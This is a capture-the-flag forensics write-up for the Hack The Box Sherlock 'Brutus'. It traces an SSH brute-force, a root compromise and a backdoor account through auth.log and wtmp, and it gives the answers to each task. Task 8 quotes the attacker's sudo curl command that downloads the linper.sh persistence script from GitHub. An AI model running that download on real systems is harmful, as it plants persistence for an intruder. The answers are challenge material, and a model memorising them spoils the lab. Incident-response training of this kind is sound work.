---
layout: writeup
title: Brutus
permalink: /writeups/htb/sherlocks/brutus/
---

# Sherlock Name: Brutus
<img src="images/Brutus_1.png" alt="Brutus Logo" width="250">


## 1. Introduction

### Sherlock info:

**Platform:** Hack The Box

**Difficulty:** Very Easy

**Description:** This  is a very easy Sherlock, you will familiarize yourself with Unix auth.log and wtmp logs. We'll explore a scenario where a Confluence server was brute-forced via its SSH service. After gaining access to the server, the attacker performed additional activities, which we can track using auth.log. Although auth.log is primarily used for brute-force analysis, we will delve into the full potential of this artifact in our investigation, including aspects of privilege escalation, persistence, and even some visibility into command execution.

## 2. Solution:

After extracting the Brutus zip file, we obtained these three files:

![Brutus](images/Brutus_2.png)

Let's take a look at the contentd of these files:

**Auth.log** :

![Brutus](images/Brutus_3.png)

In this part, we need to use the Python script to check the contents of the **wtmp** log file:

![Brutus](images/Brutus_4.png)

### Tasks

Task 1:  *Analyze the auth.log. What is the IP address used by the attacker to carry out a brute force attack?*

Checking the file, we can see many suspicious authentication attempts from the IP 65.2.161.65:

![Brutus](images/Brutus_5.png)

 These actions are unusual for a normal user, so we can investigate this IP address further. We are going to filtre this IP to check all  of its activity:

![Brutus](images/Brutus_6.png)

With this last capture, we can confirm that this IP was performing a brute-force attack againts the SSH service in order to gain access, since the attemps were made in a short time span from different ports on the attaker's IP, trying to authenticate as diferent users such as admin and backups. This evidence confirms that  the IP addres belongs to a malicious actor.

<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 1</span>

  <code> IP: 65.2.161.65 </code>

</div>


Task 2: *The bruteforce attempts were successful and attacker gained access to an account on the server. What is the username of the account?*

In this part, you can still use the grep tool to filtre the accepted authentication attempts from the attacker's IP, this will give you the following results:

![Brutus](images/Brutus_7.png)

Consequently, we know that the attacker's IP made the first succesful guess of the root user's password at 06:31:40.


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 2</span>

  <code> User: root </code>

</div>


Task 3: *Identify the UTC timestamp when the attacker logged in manually to the server and established a terminal session to carry out their objectives. The login time will be different than the authentication time, and can be found in the wtmp artifact.*

With the last capture we can distinguish between the actions performed during the brute-force attempt those from the manual authentication attemtp as root:

![Brutus](images/Brutus_8.png)
We can see the successful authentication from the port 34782 and the subsequent disconection, These actions ocurred within a very short timeframe at 06:31:40. This is typical behavior for a brute-force attack; the actor's attack validates succesful access to the root user and disconects immediately after confirming it .

In the second entry, we can identify the the other successful authentication from the port 53184, Running the same command yields these results:

![Brutus](images/Brutus_9.png)

The timestamps for the accepted connection and the disconnection from the same port differ, confirming that this was a manual login folloiwng the brute-force attack.

In the other file (wtmp), we can find the exact time of the terminal session connection, which occurred just one second after the credentials were accepted.

![Brutus](images/Brutus_11.png)


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 3</span>

  <code> Timestamp: 2024-03-06 06:32:45 </code>

</div>


Task 4: *SSH login sessions are tracked and assigned a session number upon login. What is the session number assigned to the attacker's session for the user account from Question 2*?

To do this, we only need to use the grep tool to view log lines following the accepted connection, allowing us to check the session ID.

![Brutus](images/Brutus_12.png)


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 4</span>

  <code> Session: 37 </code>

</div>



Task 5: *The attacker added a new user as part of their persistence strategy on the server and gave this new user account higher privileges. What is the name of this account?*

In the next capture, we can see that the attacker  succsesfully connected as the user cyberjunkie.


![Brutus](images/Brutus_13.png)

 We can determine whether this is the user the attacker created, and we can see the following:

![Brutus](images/Brutus_15.png)

This capture confirm that the user named **cyberjunkie** was created as a result of the intrusion. The account was added during the manual login period, and the attacker granted it permissions afterward.


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 5</span>

  <code> User: cyberjunkie </code>

</div>



Task 6: What is the MITRE ATT&CK sub-technique ID used for persistence by creating a new account?

We can search for something like "Create Account: Local Account, Sub-techique" on the MITRE ATT&CK  website to find the sub-technique ID:

![Brutus](images/Brutus_16.png)


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 6</span>

  <code> Sub-technique ID: T1136.001 </code>

</div>



Task 7: *What time did the attacker's first SSH session end according to auth.log?*

We can identify this solely by the disconnection status because we know that the manual login port was 53184, which differs from the brute-force attack port.

![Brutus](images/Brutus_17.png)


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 7</span>

  <code> Time of the first SSH session: 2024-03-06 06:37:24 </code>

</div>



Task 8: *The attacker logged into their backdoor account and utilized their higher privileges to download a script. What is the full command executed using sudo?*

Whe can identify this easily by filtering for the cyberjunkie user, allowing us to check whether that user executed a command to run a script.

![Brutus](images/Brutus_18.png)


<div class="answer-box">

  <span class="answer-label">ANSWER TO TASK 8</span>

  <code> Command: "/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh" </code>

</div>


Extra: The goal of that code is to gain persistence on the target machine.


That’s all. Thank you for reading.
